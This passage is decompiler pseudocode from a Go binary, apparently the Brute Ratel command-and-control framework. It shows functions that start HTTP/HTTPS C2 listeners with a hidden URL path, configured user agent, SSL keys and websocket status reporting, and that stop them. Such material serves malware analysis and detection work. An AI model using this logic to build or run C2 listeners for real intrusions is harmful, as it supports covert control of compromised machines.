  main.c2_arghandler *v48; // rcx
  void **v49; // r11
  uint8 *v50; // rbx
  void **v51; // r11
  uint8 *data; // rsi
  void **v53; // r11
  main.c2_arghandler *v54; // rdx
  `net/http.ServeMux` **v55; // rax
  `net/http.ServeMux` *v56; // rdx
  void **v57; // r11
  __int64 v58; // rbx
  uint8 *v59; // rcx
  void **v60; // r11
  `net/http.Server` *v61; // rcx
  void **v62; // r11
  uint8 *v63; // rdx
  void **v64; // r11
  uint8 *v65; // rdx
  `github.com/gorilla/websocket.Conn` *v66; // rbx
  void *v67; // rsi
  void **v68; // r11
  __int64 v69; // rax
  void *v71; // rbx
  char v72; // [rsp+4Fh] [rbp-89h] BYREF
  __int64 v73; // [rsp+50h] [rbp-88h]
  __int64 v74; // [rsp+58h] [rbp-80h]
  __int64 v75; // [rsp+60h] [rbp-78h]
  __int64 v76; // [rsp+68h] [rbp-70h]
  `net/http.ServeMux` *`p_net/http.ServeMux`; // [rsp+70h] [rbp-68h]
  main.c2_arghandler *p_main.c2_arghandler; // [rsp+78h] [rbp-60h]
  main.c2_arghandler *v79; // [rsp+80h] [rbp-58h]
  uint8 *v80; // [rsp+88h] [rbp-50h]
  uint8 *v81; // [rsp+90h] [rbp-48h] BYREF
  uint8 *v82; // [rsp+98h] [rbp-40h]
  void *v83; // [rsp+A0h] [rbp-38h]
  void (__golang **v84)(); // [rsp+A8h] [rbp-30h]
  context.Context v85; // [rsp+B0h] [rbp-28h]
  `*net/http.Server` v86; // [rsp+C0h] [rbp-18h]
  _QWORD *v87; // [rsp+C8h] [rbp-10h]
  void *v88; // [rsp+E0h] [rbp+8h]
  void *v89; // [rsp+E0h] [rbp+8h]
  uint8 *v90; // [rsp+E8h] [rbp+10h]
  uint8 *v91; // [rsp+E8h] [rbp+10h]
  __int64 v92; // [rsp+F0h] [rbp+18h]
  __int64 v93; // [rsp+F0h] [rbp+18h]
  `github.com/gorilla/websocket.Conn` *v94; // [rsp+F8h] [rbp+20h]
  `github.com/gorilla/websocket.Conn` *v95; // [rsp+F8h] [rbp+20h]
  `net/http.Server` *`p_net/http.Server`; // 0:rax.8
  $75EDAB0C55F3EBAA3939FA42CA91BD49 *v97; // 0:rax.8
  $40093F27315F398F610BEC6400DBDA41 *v98; // 0:rax.8
  `struct { F uintptr; .autotmp_40 string }` *`p_struct { F uintptr; .autotmp_40 string }`; // 0:rax.8
  $17B1775A00515F5AC1687466D337BAAF *v100; // 0:rax.8
  `struct { F uintptr; .autotmp_41 string }` *`p_struct { F uintptr; .autotmp_41 string }`; // 0:rax.8
  $40093F27315F398F610BEC6400DBDA41 *v102; // 0:rax.8
  `struct { F uintptr; .autotmp_39 string }` *`p_struct { F uintptr; .autotmp_39 string }`; // 0:rax.8
  $7150083D558B00F858C36CE3DD5D9981 *v104; // 0:rax.8
  _2__QWORDs v105; // 0:kr00_16.16
  _2__QWORDs v106; // 0:kr10_16.16
  _2__QWORDs v107; // 0:kr40_16.16
  error v108; // 0:kr50_16.16
  _2__QWORDs v109; // 0:kr60_16.16
  _2__QWORDs v110; // 0:kr70_16.16
  _2__QWORDs v111; // 0:kr80_16.16
  error v112; // 0:kr90_16.16
  _3__QWORDs v113; // 0:kr20_24.24
  context.Context v114; // 0:rbx.8,8:rcx.8
  context.Context v115; // 0:rbx.8,8:rcx.8

  while ( (unsigned __int64)&v81 <= *(_QWORD *)(v4 + 16) )
  {
    v89 = a1;
    v91 = a2;
    v93 = a3;
    v95 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v89;
    a2 = v91;
    a3 = v93;
    a4 = v95;
  }
  v87 = nullptr;
  v88 = a1;
  v92 = a3;
  v90 = a2;
  v94 = a4;
  v72 = 0;
  v5 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, a1, "host", 4);
  if ( (RTYPE *)*v5 != &RTYPE_string )
    runtime.panicdottypeE(*v5, &RTYPE_string, &`RTYPE_interface {}`);
  v6 = v5[1];
  v85.tab = *(void **)v6;
  v76 = *(_QWORD *)(v6 + 8);
  v7 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v88, "port", 4);
  if ( *(RTYPE **)v7 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v7, &RTYPE_string, &`RTYPE_interface {}`);
  v105 = runtime.concatstring3(
           0,
           v85.tab,
           v76,
           &unk_90EFD8,
           1,
           **(_QWORD **)(v7 + 8),
           *(_QWORD *)(*(_QWORD *)(v7 + 8) + 8LL));
  v82 = (uint8 *)v105._0;
  v75 = v105._1;
  `p_net/http.ServeMux` = (`net/http.ServeMux` *)runtime.newobject(&`RTYPE_net/http.ServeMux`);
  `p_net/http.Server` = (`net/http.Server` *)runtime.newobject(&`RTYPE_net/http.Server`);
  `p_net/http.Server`->Addr = 0;
  memset(&`p_net/http.Server`->Addr.len, 0, 224);
  if ( dword_B89DB0 != 0 )
  {
    v9 = runtime.gcWriteBarrier2();
    v8 = v82;
    *v9 = v82;
    v9[1] = `p_net/http.Server`->Addr.str;
  }
  else
  {
    v8 = v82;
  }
  `p_net/http.Server`->Addr.str = v8;
  `p_net/http.Server`->Addr.len = v75;
  `p_net/http.Server`->Handler.tab = `go.itab.*http.ServeMux,*http.Handler`;
  if ( dword_B89DB0 != 0 )
  {
    v11 = runtime.gcWriteBarrier2();
    v10 = `p_net/http.ServeMux`;
    *v11 = `p_net/http.ServeMux`;
    v11[1] = `p_net/http.Server`->Handler.data;
  }
  else
  {
    v10 = `p_net/http.ServeMux`;
  }
  v86 = `p_net/http.Server`;
  `p_net/http.Server`->Handler.data = v10;
  v113 = context.WithCancel(`go.itab.*context.backgroundCtx,*context.Context`, &unk_B89820);
  v84 = (void (__golang **)())v113._2;
  v83 = (void *)v113._1;
  v85.tab = (void *)v113._0;
  v87 = (_QWORD *)v113._2;
  v72 = 1;
  v97 = ($75EDAB0C55F3EBAA3939FA42CA91BD49 *)runtime.newobject(&RTYPE_$75EDAB0C55F3EBAA3939FA42CA91BD49);
  v97->.F = (uintptr)main.run_http_listener.func1;
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier1();
    v12 = v84;
    *v13 = v84;
  }
  else
  {
    v12 = v84;
  }
  v97->cancel = v12;
  if ( v97 == nullptr )
    runtime.gopanic(&RTYPE_string, &sHttpNilHandler);
  `net/http.(*ServeMux).Handle`(
    `p_net/http.ServeMux`,
    "/c0d817e3675adf34f1839e58e46ecb63",
    33,
    `go.itab.*http.HandlerFunc,*http.Handler`,
    v97);
  v14 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v88, &unk_84C0FF, 3);
  if ( (RTYPE *)*v14 == &RTYPE_bool && (unsigned __int8)runtime.efaceeq(*v14, v14[1], &unk_B2D6C0) != 0 )
  {
    v46 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v88, "useragent", 9);
    if ( (RTYPE *)*v46 != &RTYPE_string )
      runtime.panicdottypeE(*v46, &RTYPE_string, &`RTYPE_interface {}`);
    v47 = v46[1];
    v85.data = *(void **)v47;
    v76 = *(_QWORD *)(v47 + 8);
    v79 = (main.c2_arghandler *)runtime.newobject(&RTYPE_main.c2_arghandler);
    v110 = runtime.concatstring2(0, "http://", 7, v82, v75);
    v48 = v79;
    v79->this_c2.len = v110._1;
    if ( dword_B89DB0 != 0 )
    {
      v49 = runtime.gcWriteBarrier2();
      *v49 = (void *)v110._0;
      v49[1] = v48->this_c2.str;
    }
    v48->this_c2.str = (uint8 *)v110._0;
    v48->this_c2_id.len = v92;
    if ( dword_B89DB0 != 0 )
    {
      v51 = runtime.gcWriteBarrier2();
      v50 = v90;
      *v51 = v90;
      v51[1] = v48->this_c2_id.str;
    }
    else
    {
      v50 = v90;
    }
    v48->this_c2_id.str = v50;
    v48->useragent.len = v76;
    if ( dword_B89DB0 != 0 )
    {
      v53 = runtime.gcWriteBarrier2();
      data = (uint8 *)v85.data;
      *v53 = v85.data;
      v53[1] = v48->useragent.str;
    }
    else
    {
      data = (uint8 *)v85.data;
    }
    v48->useragent.str = data;
    v102 = ($40093F27315F398F610BEC6400DBDA41 *)runtime.newobject(&RTYPE_$40093F27315F398F610BEC6400DBDA41);
    v102->F = (uintptr)`main.(*c2_arghandler).http_request_handler-fm`;
    v54 = v79;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v79;
    v102->R = v54;
    if ( v102 == nullptr )
      runtime.gopanic(&RTYPE_string, &sHttpNilHandler);
    `net/http.(*ServeMux).Handle`(`p_net/http.ServeMux`, L"/", 1, `go.itab.*http.HandlerFunc,*http.Handler`, v102);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v55 = (`net/http.ServeMux` **)runtime.mapassign_faststr(
                                    &`RTYPE_map[string]*net/http.ServeMux`,
                                    qword_B59098,
                                    v90,
                                    v92);
    if ( dword_B89DB0 != 0 )
    {
      v57 = runtime.gcWriteBarrier2();
      v56 = `p_net/http.ServeMux`;
      *v57 = `p_net/http.ServeMux`;
      v57[1] = *v55;
    }
    else
    {
      v56 = `p_net/http.ServeMux`;
    }
    *v55 = v56;
    v58 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v58 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v58);
    v111 = runtime.concatstring2(0, "Starting listener http://", 25, v82, v75);
    v76 = v111._1;
    v85.data = (void *)v111._0;
    `p_struct { F uintptr; .autotmp_39 string }` = (`struct { F uintptr; .autotmp_39 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_39 string }`);
    `p_struct { F uintptr; .autotmp_39 string }`->.F = (uintptr)main.run_http_listener.func4;
    `p_struct { F uintptr; .autotmp_39 string }`->.autotmp_39.len = v76;
    if ( dword_B89DB0 != 0 )
    {
      v60 = runtime.gcWriteBarrier1();
      v59 = (uint8 *)v85.data;
      *v60 = v85.data;
    }
    else
    {
      v59 = (uint8 *)v85.data;
    }
    `p_struct { F uintptr; .autotmp_39 string }`->.autotmp_39.str = v59;
    runtime.newproc(`p_struct { F uintptr; .autotmp_39 string }`);
    v104 = ($7150083D558B00F858C36CE3DD5D9981 *)runtime.newobject(&RTYPE_$7150083D558B00F858C36CE3DD5D9981);
    v104->.F = (uintptr)main.run_http_listener.func2;
    if ( dword_B89DB0 != 0 )
    {
      v62 = runtime.gcWriteBarrier1();
      v61 = v86;
      *v62 = v86;
    }
    else
    {
      v61 = v86;
    }
    v104->c2_server_socket = v61;
    v104->listener_address.len = v75;
    if ( dword_B89DB0 != 0 )
    {
      v64 = runtime.gcWriteBarrier1();
      v63 = v82;
      *v64 = v82;
    }
    else
    {
      v63 = v82;
    }
    v104->listener_address.str = v63;
    v104->listener_name.len = v92;
    if ( dword_B89DB0 != 0 )
    {
      v68 = runtime.gcWriteBarrier3();
      v65 = v90;
      *v68 = v90;
      v66 = v94;
      v68[1] = v94;
      v67 = v88;
      v68[2] = v88;
    }
    else
    {
      v65 = v90;
      v66 = v94;
      v67 = v88;
    }
    v104->listener_name.str = v65;
    v104->ws_client = v66;
    v104->listener_config = v67;
    runtime.newproc(v104);
    v69 = (*((__int64 (__golang **)(void *))v85.tab + 4))(v83);
    runtime.chanrecv1(v69, &v72);
    v115.tab = v85.tab;
    v115.data = v83;
    v112 = `net/http.(*Server).Shutdown`(v86, v115);
    v71 = v112.data;
    if ( v112.tab != nullptr )
      runtime.newproc(off_895770);
  }
  else
  {
    v15 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v88, &unk_84C0FF, 3);
    if ( *(RTYPE **)v15 != &RTYPE_bool )
      runtime.panicdottypeE(*(_QWORD *)v15, &RTYPE_bool, &`RTYPE_interface {}`);
    if ( **(_BYTE **)(v15 + 8) != 0 )
    {
      v16 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v88, "useragent", 9);
      if ( (RTYPE *)*v16 != &RTYPE_string )
        runtime.panicdottypeE(*v16, &RTYPE_string, &`RTYPE_interface {}`);
      v17 = v16[1];
      v85.data = *(void **)v17;
      v76 = *(_QWORD *)(v17 + 8);
      p_main.c2_arghandler = (main.c2_arghandler *)runtime.newobject(&RTYPE_main.c2_arghandler);
      v106 = runtime.concatstring2(0, "https://", 8, v82, v75);
      v18 = p_main.c2_arghandler;
      p_main.c2_arghandler->this_c2.len = v106._1;
      if ( dword_B89DB0 != 0 )
      {
        v19 = runtime.gcWriteBarrier2();
        *v19 = (void *)v106._0;
        v19[1] = v18->this_c2.str;
      }
      v18->this_c2.str = (uint8 *)v106._0;
      v18->this_c2_id.len = v92;
      if ( dword_B89DB0 != 0 )
      {
        v21 = runtime.gcWriteBarrier2();
        v20 = v90;
        *v21 = v90;
        v21[1] = v18->this_c2_id.str;
      }
      else
      {
        v20 = v90;
      }
      v18->this_c2_id.str = v20;
      v18->useragent.len = v76;
      if ( dword_B89DB0 != 0 )
      {
        v23 = runtime.gcWriteBarrier2();
        v22 = (uint8 *)v85.data;
        *v23 = v85.data;
        v23[1] = v18->useragent.str;
      }
      else
      {
        v22 = (uint8 *)v85.data;
      }
      v18->useragent.str = v22;
      v98 = ($40093F27315F398F610BEC6400DBDA41 *)runtime.newobject(&RTYPE_$40093F27315F398F610BEC6400DBDA41);
      v98->F = (uintptr)`main.(*c2_arghandler).http_request_handler-fm`;
      v24 = p_main.c2_arghandler;
      if ( dword_B89DB0 != 0 )
        *runtime.gcWriteBarrier1() = p_main.c2_arghandler;
      v98->R = v24;
      if ( v98 == nullptr )
        runtime.gopanic(&RTYPE_string, &sHttpNilHandler);
      `net/http.(*ServeMux).Handle`(`p_net/http.ServeMux`, L"/", 1, `go.itab.*http.HandlerFunc,*http.Handler`, v98);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v25 = (`net/http.ServeMux` **)runtime.mapassign_faststr(
                                      &`RTYPE_map[string]*net/http.ServeMux`,
                                      qword_B59098,
                                      v90,
                                      v92);
      if ( dword_B89DB0 != 0 )
      {
        v27 = runtime.gcWriteBarrier2();
        v26 = `p_net/http.ServeMux`;
        *v27 = `p_net/http.ServeMux`;
        v27[1] = *v25;
      }
      else
      {
        v26 = `p_net/http.ServeMux`;
      }
      *v25 = v26;
      v80 = *(uint8 **)qword_B59050;
      v73 = *(_QWORD *)(qword_B59050 + 8);
      v81 = *(uint8 **)qword_B59048;
      v74 = *(_QWORD *)(qword_B59048 + 8);
      v28 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v28 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v28);
      v107 = runtime.concatstring2(0, "Starting listener https://", 26, v82, v75);
      v76 = v107._1;
      v85.data = (void *)v107._0;
      `p_struct { F uintptr; .autotmp_40 string }` = (`struct { F uintptr; .autotmp_40 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_40 string }`);
      `p_struct { F uintptr; .autotmp_40 string }`->.F = (uintptr)main.run_http_listener.func6;
      `p_struct { F uintptr; .autotmp_40 string }`->.autotmp_40.len = v76;
      if ( dword_B89DB0 != 0 )
      {
        v30 = runtime.gcWriteBarrier1();
        v29 = (uint8 *)v85.data;
        *v30 = v85.data;
      }
      else
      {
        v29 = (uint8 *)v85.data;
      }
      `p_struct { F uintptr; .autotmp_40 string }`->.autotmp_40.str = v29;
      runtime.newproc(`p_struct { F uintptr; .autotmp_40 string }`);
      v100 = ($17B1775A00515F5AC1687466D337BAAF *)runtime.newobject(&RTYPE_$17B1775A00515F5AC1687466D337BAAF);
      v100->.F = (uintptr)main.run_http_listener.func3;
      if ( dword_B89DB0 != 0 )
      {
        v32 = runtime.gcWriteBarrier1();
        v31 = v86;
        *v32 = v86;
      }
      else
      {
        v31 = v86;
      }
      v100->c2_server_socket = v31;
      v100->sslcert.len = v74;
      if ( dword_B89DB0 != 0 )
      {
        v34 = runtime.gcWriteBarrier1();
        v33 = v81;
        *v34 = v81;
      }
      else
      {
        v33 = v81;
      }
      v100->sslcert.str = v33;
      v100->sslkey.len = v73;
      v35 = v80;
      if ( dword_B89DB0 != 0 )
        *runtime.gcWriteBarrier1() = v80;
      v100->sslkey.str = v35;
      v100->listener_address.len = v75;
      if ( dword_B89DB0 != 0 )
      {
        v37 = runtime.gcWriteBarrier1();
        v36 = v82;
        *v37 = v82;
      }
      else
      {
        v36 = v82;
      }
      v100->listener_address.str = v36;
      v100->listener_name.len = v92;
      if ( dword_B89DB0 != 0 )
      {
        v41 = runtime.gcWriteBarrier3();
        v38 = v90;
        *v41 = v90;
        v39 = v94;
        v41[1] = v94;
        v40 = v88;
        v41[2] = v88;
      }
      else
      {
        v38 = v90;
        v39 = v94;
        v40 = v88;
      }
      v100->listener_name.str = v38;
      v100->ws_client = v39;
      v100->listener_config = v40;
      runtime.newproc(v100);
      v42 = (*((__int64 (__golang **)(void *))v85.tab + 4))(v83);
      runtime.chanrecv1(v42, &v72);
      v114.tab = v85.tab;
      v114.data = v83;
      v108 = `net/http.(*Server).Shutdown`(v86, v114);
      v71 = v108.data;
      if ( v108.tab != nullptr )
        runtime.newproc(off_895778);
    }
    else
    {
      v109 = runtime.concatstring2(0, "Error creating listener: ", 25, v82, v75);
      v76 = v109._1;
      v85.tab = (void *)v109._0;
      `p_struct { F uintptr; .autotmp_41 string }` = (`struct { F uintptr; .autotmp_41 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_41 string }`);
      `p_struct { F uintptr; .autotmp_41 string }`->.F = (uintptr)main.run_http_listener.func8;
      `p_struct { F uintptr; .autotmp_41 string }`->.autotmp_41.len = v76;
      if ( dword_B89DB0 != 0 )
      {
        v44 = runtime.gcWriteBarrier1();
        tab = (uint8 *)v85.tab;
        *v44 = v85.tab;
      }
      else
      {
        tab = (uint8 *)v85.tab;
      }
      `p_struct { F uintptr; .autotmp_41 string }`->.autotmp_41.str = tab;
      runtime.newproc(`p_struct { F uintptr; .autotmp_41 string }`);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v90, v92);
      v45 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v45 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v45);
      runtime.newproc(off_8956D8);
    }
  }
  v72 = 0;
  return ((__int64 (__golang *)(_QWORD, void *))*v87)(*v87, v71);
}


/* ---- main.run_http_listener.func1  @ ./brute_listener_api.go:2554  ---- */


/* ---- main.run_http_listener.func1.1  @ ./brute_listener_api.go:2583  ---- */


/* ---- main.run_http_listener.func4  @ ./brute_listener_api.go:2612  ---- */


/* ---- main.run_http_listener.func2  @ ./brute_listener_api.go:2613  ---- */


/* ---- main.run_http_listener.func2.1  @ ./brute_listener_api.go:2616  ---- */


/* ---- main.run_http_listener.func5  @ ./brute_listener_api.go:2639  ---- */
// main.run_http_listener.func5
__int64 __golang main.run_http_listener.func5(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Listener killed", 15);
}


/* ---- main.run_http_listener.func6  @ ./brute_listener_api.go:2650  ---- */


/* ---- main.run_http_listener.func3  @ ./brute_listener_api.go:2651  ---- */


/* ---- main.run_http_listener.func3.1  @ ./brute_listener_api.go:2654  ---- */


/* ---- main.run_http_listener.func7  @ ./brute_listener_api.go:2677  ---- */
// main.run_http_listener.func7
__int64 __golang main.run_http_listener.func7(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Listener killed", 15);
}


/* ---- main.run_http_listener.func8  @ ./brute_listener_api.go:2681  ---- */


/* ---- main.br_stoplistener  @ ./brute_listener_api.go:2692  ---- */
// main.br_stoplistener
__int64 __golang main.br_stoplistener(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5, __int64 a6, void *a7)
{
  __int64 v7; // r14
  _QWORD *v8; // rax
  void *v9; // rdx
  _QWORD *v10; // rax
  void *v11; // rcx
  _QWORD *v12; // rax
  __int64 v13; // rdx
  void **v14; // r11
  __int64 *v15; // rdx
  __int64 v16; // r8
  __int64 v17; // rdx
  RTYPE *v18; // rdx
  __int64 v19; // rsi
  unsigned __int32 v20; // r8d
  __int64 v21; // rbx
  bool v22; // zf
  _QWORD *v23; // rax
  uint8 **v24; // rdx
  _QWORD *v25; // rax
  uint8 **v26; // rdx
  char *v27; // rax
  __int64 v28; // rcx
  __int64 v29; // rbx
  __int64 v30; // rax
  _QWORD *v31; // rax
  __int64 *v32; // rcx
  unsigned __int32 v33; // esi
  $03F2792778FA7604B9D9DABBD67D07FB *v34; // rbx
  uint8 *v35; // rdx
  void **v36; // r11
  uint8 *v37; // rdx
  net.Resolver *v38; // rsi
  void **v39; // r11
  __int64 v40; // rsi
  __int64 v41; // rcx
  __int64 v42; // rbx
  __int64 v43; // rax
  _QWORD *v44; // rax
  void *v45; // rdx
  _QWORD *v46; // rax
  void *v47; // rcx
  _QWORD *v48; // rax
  __int64 v49; // rcx
  void **v50; // r11
  _QWORD *v51; // rax
  __int64 v52; // rcx
  void **v53; // r11
  __int64 result; // rax
  char v55; // al
  _QWORD *v56; // rax
  void *v57; // rdx
  _QWORD *v58; // rax
  void *v59; // rcx
  _QWORD *v60; // rax
  __int64 v61; // rcx
  void **v62; // r11
  _QWORD *v63; // rax
  __int64 v64; // rdx
  void **v65; // r11
  _QWORD *v66; // rax
  __int64 v67; // rdx
  void **v68; // r11
  __int64 v69; // rax
  __int64 v70; // rbx
  __int64 v71; // rax
  `net/http.Transport` *v72; // rcx
  void **v73; // r11
  `net/http.Transport` *v74; // rcx
  void **v75; // r11
  uint8 *v76; // rdx
  void **v77; // r11
  __int64 v78; // rcx
  __int64 v79; // rdx
  __int64 v80; // rbx
  __int64 v81; // rax
  __int64 v82; // rax
  `map[string]interface {}` *v83; // rsi
  void **v84; // r11
  __int64 v85; // rax
  __int64 v86; // rax
  __int64 v87; // rax
  __int64 v88; // rbx
  _QWORD *v89; // rax
  __int64 v90; // rdx
  void **v91; // r11
  _QWORD *v92; // rax
  void *v93; // rsi
  _QWORD *v94; // rax
  void *v95; // rcx
  _QWORD *v96; // rax
  __int64 v97; // rcx
  void **v98; // r11
  __int64 v99; // rax
  __int64 v100; // rax
  char v101; // bl
  char v102; // [rsp+6Eh] [rbp-192h]
  RTYPE *v103; // [rsp+78h] [rbp-188h]
  __int64 v104; // [rsp+80h] [rbp-180h]
  __int64 v105; // [rsp+88h] [rbp-178h]
  __int64 v106; // [rsp+90h] [rbp-170h] BYREF
  __int64 v107; // [rsp+98h] [rbp-168h]
  __int64 v108; // [rsp+A0h] [rbp-160h]
  signed __int64 v109; // [rsp+A8h] [rbp-158h]
  signed __int64 v110; // [rsp+B0h] [rbp-150h]
  __int64 v111; // [rsp+B8h] [rbp-148h]
  __int64 v112; // [rsp+C0h] [rbp-140h]
  __int64 v113; // [rsp+C8h] [rbp-138h]
  __int64 v114; // [rsp+D0h] [rbp-130h]
  __int64 *v115; // [rsp+D8h] [rbp-128h]
  __int64 v116; // [rsp+E0h] [rbp-120h]
  __int64 v117; // [rsp+E8h] [rbp-118h]
  __int64 v118; // [rsp+F0h] [rbp-110h]
  net.Resolver *p_net.Resolver; // [rsp+F8h] [rbp-108h]
  uint8 *v120; // [rsp+100h] [rbp-100h]
  __int64 v121; // [rsp+108h] [rbp-F8h]
  uint8 *v122; // [rsp+110h] [rbp-F0h]
  __int64 v123; // [rsp+118h] [rbp-E8h]
  char *v124; // [rsp+120h] [rbp-E0h]
  uint8 *v125; // [rsp+128h] [rbp-D8h]
  `net/http.Client` *v126; // [rsp+130h] [rbp-D0h]
  __int64 v127; // [rsp+138h] [rbp-C8h]
  __int64 v128; // [rsp+140h] [rbp-C0h]
  __int64 v129; // [rsp+148h] [rbp-B8h]
  `net/http.Transport` *`p_net/http.Transport`; // [rsp+150h] [rbp-B0h]
  __int64 v131; // [rsp+158h] [rbp-A8h]
  __int64 v132; // [rsp+160h] [rbp-A0h]
  `map[string]interface {}` *v133; // [rsp+168h] [rbp-98h]
  `map[string]interface {}` *v134; // [rsp+170h] [rbp-90h]
  _QWORD v135[3]; // [rsp+178h] [rbp-88h] BYREF
  _QWORD v136[12]; // [rsp+190h] [rbp-70h] BYREF
  __int64 (**v137)(void); // [rsp+1F0h] [rbp-10h]
  __int64 v138; // [rsp+208h] [rbp+8h]
  __int64 v139; // [rsp+210h] [rbp+10h]
  __int64 v140; // [rsp+210h] [rbp+10h]
  __int64 v141; // [rsp+218h] [rbp+18h]
  __int64 v142; // [rsp+218h] [rbp+18h]
  __int64 v143; // [rsp+220h] [rbp+20h]
  __int64 v144; // [rsp+220h] [rbp+20h]
  __int64 v145; // [rsp+228h] [rbp+28h]
  __int64 v146; // [rsp+228h] [rbp+28h]
  __int64 v147; // [rsp+230h] [rbp+30h]
  void *v148; // [rsp+238h] [rbp+38h]
  `map[string]interface {}` v149; // 0:^238.8 BYREF
  `map[string]interface {}` *`p_map[string]interface {}`; // 0:rax.8
  $03F2792778FA7604B9D9DABBD67D07FB *v151; // 0:rax.8
  `crypto/tls.Config` *`p_crypto/tls.Config`; // 0:rax.8
  `net/http.Client` *`p_net/http.Client`; // 0:rax.8
  bytes.Buffer *p_bytes.Buffer; // 0:rax.8
  __QWORD__BYTE v155; // 0:kr00_16.16
  __QWORD__BYTE v156; // 0:kr10_16.16
  _2__QWORDs v157; // 0:kr40_16.16
  _2__QWORDs v158; // 0:kr50_16.16
  _2__QWORDs v159; // 0:kr60_16.16
  _2__QWORDs v160; // 0:krC0_16.16
  _3__QWORDs v161; // 0:kr20_24.24
  _3__QWORDs v162; // 0:kr80_24.24
  _4__QWORDs All; // 0:krA0_32.32
  _4__QWORDs v164; // 0:krE0_32.32

  while ( (unsigned __int64)&v106 <= *(_QWORD *)(v7 + 16) )
  {
    v138 = a1;
    v140 = a2;
    v142 = a3;
    v144 = a4;
    v146 = a5;
    v147 = a6;
    v148 = a7;
    runtime.morestack_noctxt(a1);
    a1 = v138;
    a2 = v140;
    a3 = v142;
    a4 = v144;
    a5 = v146;
    a6 = v147;
    a7 = v148;
  }
  v137 = nullptr;
  v132 = a6;
  v145 = a5;
  v143 = a4;
  v141 = a3;
  v139 = a2;
  v114 = a1;
  v149 = a7;
  `p_map[string]interface {}` = (`map[string]interface {}` *)runtime.newobject(&`RTYPE_map[string]interface {}`);
  v134 = `p_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    runtime.wbMove(&`RTYPE_map[string]interface {}`, `p_map[string]interface {}`, &v149);
    `p_map[string]interface {}` = v134;
  }
  *`p_map[string]interface {}` = v149;
  v116 = runtime.makemap_small(`p_map[string]interface {}`);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "access", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C8;
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "status", 6);
  *v10 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v11 = (void *)v10[1];
    *runtime.gcWriteBarrier1() = v11;
  }
  v10[1] = &unk_B2D6C0;
  v131 = runtime.convT64(v114);
  v12 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "task", 4);
  *v12 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v14 = runtime.gcWriteBarrier2();
    v13 = v131;
    *v14 = (void *)v131;
    v14[1] = (void *)v12[1];
  }
  else
  {
    v13 = v131;
  }
  v12[1] = v13;
  v155 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *v134, "listener", 8);
  if ( v155._1 == 0 )
  {
    v55 = 0;
LABEL_137:
    v102 = v55;
    result = main.write_websocket(v132, v116);
    if ( (v102 & 1) != 0 )
      return (*v137)();
    return result;
  }
  if ( *(RTYPE **)v155._0 == &RTYPE_string )
  {
    v15 = *(__int64 **)(v155._0 + 8LL);
    v16 = *v15;
    v17 = v15[1];
  }
  else
  {
    v17 = 0;
    v16 = 0;
  }
  if ( *(RTYPE **)v155._0 != &RTYPE_string )
  {
    v55 = 0;
    goto LABEL_137;
  }
  v105 = v17;
  v121 = v16;
